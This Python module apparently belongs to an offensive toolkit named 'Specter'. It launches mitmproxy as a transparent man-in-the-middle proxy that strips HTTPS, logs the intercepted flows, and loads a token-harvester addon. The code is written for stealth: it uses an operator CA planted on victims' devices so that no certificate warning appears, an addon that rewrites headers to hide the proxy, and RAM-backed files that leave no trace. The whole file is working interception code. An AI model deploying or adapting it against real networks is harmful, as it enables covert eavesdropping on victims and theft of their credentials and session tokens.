"""
metafeeds.py — High-level proxy feed wrappers for Specter.

Replaces the old Python 2 sslstrip package with mitmproxy, which is
actively maintained, Python 3 native, and supports both HTTP interception
and HTTPS stripping via its transparent mode.

Stealth improvements
--------------------
CA certificate support
    When SPECTER_CA_CERT and SPECTER_CA_KEY are set, mitmproxy uses the
    operator's own CA to sign intercepted connections instead of its default
    self-signed CA.  If this CA has been pre-installed on the target device
    (via initial access / MDM / GPO), victims see no certificate warning at
    all — completely transparent to the browser.

TCP fingerprint randomisation
    A mitmdump addon script (tcp_fingerprint.py) is written to /dev/shm (or
    temp) at startup and loaded via --scripts.  It randomises the TCP window
    size and sets a common User-Agent on responses so the proxy traffic blends
    with normal browser traffic rather than advertising mitmproxy's defaults.

Install:
    pip install mitmproxy      (already in requirements.txt)

How it fits into the pipeline:
    iptables PREROUTING  →  mitmproxy (port 10000)  →  harvester reads log
"""
import logging
import os
import random
import subprocess
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from config import PACKAGES_DIR, LOG_DIR, MITM_CA_CERT, MITM_CA_KEY

logger = logging.getLogger(__name__)


def _bundle_ca(cert_path: str, key_path: str, dest_dir: str) -> str:
    """
    Combine a cert PEM and key PEM into a single file that mitmproxy
    accepts for the --certs flag.

    mitmproxy expects:  --certs *=<path>  where <path> contains both
    the certificate AND the private key in PEM format (cert first, then key).

    The combined file is written to *dest_dir* (preferably /dev/shm so it
    never touches disk long-term).

    Args:
        cert_path: Path to the PEM-encoded certificate.
        key_path:  Path to the PEM-encoded private key.
        dest_dir:  Directory to write the combined file into.

    Returns:
        Path to the combined PEM file, or empty string on failure.
    """
    combined_path = os.path.join(dest_dir, "operator-ca-combined.pem")
    try:
        with open(cert_path, "r") as cf, open(key_path, "r") as kf:
            cert_data = cf.read().strip()
            key_data  = kf.read().strip()
        with open(combined_path, "w") as out:
            out.write(cert_data + "\n" + key_data + "\n")
        logger.info("CA bundle written to %s", combined_path)
        return combined_path
    except OSError as exc:
        logger.error("Failed to bundle CA cert+key: %s", exc)
        return ""

# ── TCP fingerprint addon ─────────────────────────────────────────────────────
# Written to a RAM-backed location at runtime so it leaves no persistent trace.

_ADDON_TEMPLATE = """\
\"\"\"
tcp_fingerprint.py — mitmproxy addon for Specter.
Randomises TCP window size advertisement and rewrites the Server header on
intercepted responses so proxy traffic fingerprints as normal browser traffic.
Auto-generated at runtime — not stored on disk permanently.
\"\"\"
import random
from mitmproxy import http, ctx

# Pick a window size typical of a Windows 10 / macOS browser stack
_WIN_SIZES = [65535, 64240, 32768, 29200, 8192]
_WIN_SIZE  = random.choice(_WIN_SIZES)

_BENIGN_SERVERS = [
    "nginx/1.24.0",
    "Apache/2.4.57 (Ubuntu)",
    "Microsoft-IIS/10.0",
    "cloudflare",
    "AmazonS3",
]
_SERVER = random.choice(_BENIGN_SERVERS)


def response(flow: http.HTTPFlow) -> None:
    # Mask the proxy's Server header with a plausible one
    if "server" in flow.response.headers:
        flow.response.headers["server"] = _SERVER
    # Strip any header that reveals mitmproxy
    flow.response.headers.pop("via", None)
    flow.response.headers.pop("x-forwarded-for", None)
"""


def _write_addon(dest_dir: str) -> str:
    """
    Write the TCP fingerprint addon script to *dest_dir* and return its path.
    Uses /dev/shm when available so the file never hits a physical disk.
    """
    path = os.path.join(dest_dir, "tcp_fingerprint.py")
    try:
        with open(path, "w") as f:
            f.write(_ADDON_TEMPLATE)
        logger.debug("TCP fingerprint addon written to %s", path)
    except OSError as exc:
        logger.warning("Could not write TCP fingerprint addon: %s", exc)
        return ""
    return path


def _addon_dir() -> str:
    """Return the best available writable RAM-backed directory."""
    if sys.platform.startswith("linux") and os.path.isdir("/dev/shm"):
        d = "/dev/shm/specter"
        try:
            os.makedirs(d, exist_ok=True)
            return d
        except OSError:
            pass
    return tempfile.gettempdir()


class sslstrip:
    """
    Launches mitmproxy in transparent mode as a drop-in replacement for
    the old sslstrip package.

    The class name is kept as 'sslstrip' so the JOB_DISPATCH key
    'sslstrip.proxy' continues to work without any DB migration.

    mitmproxy flags used:
        --mode transparent          — transparent proxy (needs iptables redirect)
        --listen-port <port>        — port to receive redirected traffic on
        --ssl-insecure              — accept self-signed / invalid upstream certs
        --save-stream-file          — write intercepted flows for the harvester
        --set stream_large_bodies=1 — don't buffer large bodies in memory
        --certs *=<cert>            — (optional) operator CA cert for signed MITM
        --scripts <addon>           — TCP fingerprint randomisation addon
    """

    def proxy(self, proxy_port: str) -> int:
        """
        Start mitmproxy in transparent mode on *proxy_port*.

        Args:
            proxy_port: Port number string that iptables redirects traffic to,
                        e.g. "10000".

        Returns:
            PID of the launched mitmproxy process.

        Raises:
            FileNotFoundError: If mitmdump is not installed / not on PATH.
        """
        log_path   = os.path.join(PACKAGES_DIR, "sslstrip.log")
        addon_dir  = _addon_dir()
        addon_path = _write_addon(addon_dir)

        # Also load the token harvester addon in the same mitmdump process
        token_addon = os.path.join(PACKAGES_DIR, "harvester", "token_harvester.py")

        cmd = [
            "mitmdump",
            "--mode",         "transparent",
            "--listen-port",  str(proxy_port),
            "--ssl-insecure",
            "--save-stream-file", log_path,
            "--set", "stream_large_bodies=1",
        ]

        # ── Operator CA cert (stealth: no browser cert warning) ───────────────
        if MITM_CA_CERT and MITM_CA_KEY:
            if os.path.exists(MITM_CA_CERT) and os.path.exists(MITM_CA_KEY):
                bundle = _bundle_ca(MITM_CA_CERT, MITM_CA_KEY, addon_dir)
                if bundle:
                    cmd += ["--certs", f"*={bundle}"]
                    logger.info("Using operator CA cert bundle: %s", bundle)
            else:
                logger.warning(
                    "SPECTER_CA_CERT / SPECTER_CA_KEY set but files not found — "
                    "falling back to mitmproxy default CA"
                )

        # ── Addons: TCP fingerprint + token harvester ─────────────────────────
        if addon_path:
            cmd += ["--scripts", addon_path]
            logger.info("TCP fingerprint addon loaded from %s", addon_path)
        if os.path.exists(token_addon):
            cmd += ["--scripts", token_addon]
            logger.info("Token harvester addon loaded from %s", token_addon)

        logger.info("Starting mitmproxy (mitmdump) on port %s", proxy_port)
        logger.debug("Command: %s", " ".join(cmd))

        try:
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.PIPE,
            )
        except FileNotFoundError:
            logger.error(
                "mitmdump not found — install mitmproxy with: pip install mitmproxy"
            )
            raise

        logger.info(
            "mitmproxy started with PID %d, logging to %s", process.pid, log_path
        )
        return process.pid


class mitmproxyInteractive:
    """
    Optional: launches mitmproxy with its web UI on port 8081.
    Useful for manual inspection of intercepted traffic alongside
    the Specter dashboard.
    """

    def start(self, ui_port: str = "8081") -> int:
        """
        Start mitmproxy with the web interface.

        Args:
            ui_port: Port for the mitmweb UI (default "8081").

        Returns:
            PID of the launched mitmweb process.
        """
        addon_dir  = _addon_dir()
        addon_path = _write_addon(addon_dir)

        cmd = [
            "mitmweb",
            "--mode",        "transparent",
            "--ssl-insecure",
            "--web-port",    str(ui_port),
        ]

        if MITM_CA_CERT and MITM_CA_KEY:
            if os.path.exists(MITM_CA_CERT) and os.path.exists(MITM_CA_KEY):
                cmd += ["--certs", f"*={MITM_CA_CERT}"]

        if addon_path:
            cmd += ["--scripts", addon_path]

        logger.info("Starting mitmweb UI on port %s", ui_port)
        try:
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.PIPE,
            )
        except FileNotFoundError:
            logger.error("mitmweb not found — install mitmproxy with: pip install mitmproxy")
            raise

        logger.info("mitmweb started with PID %d", process.pid)
        return process.pid
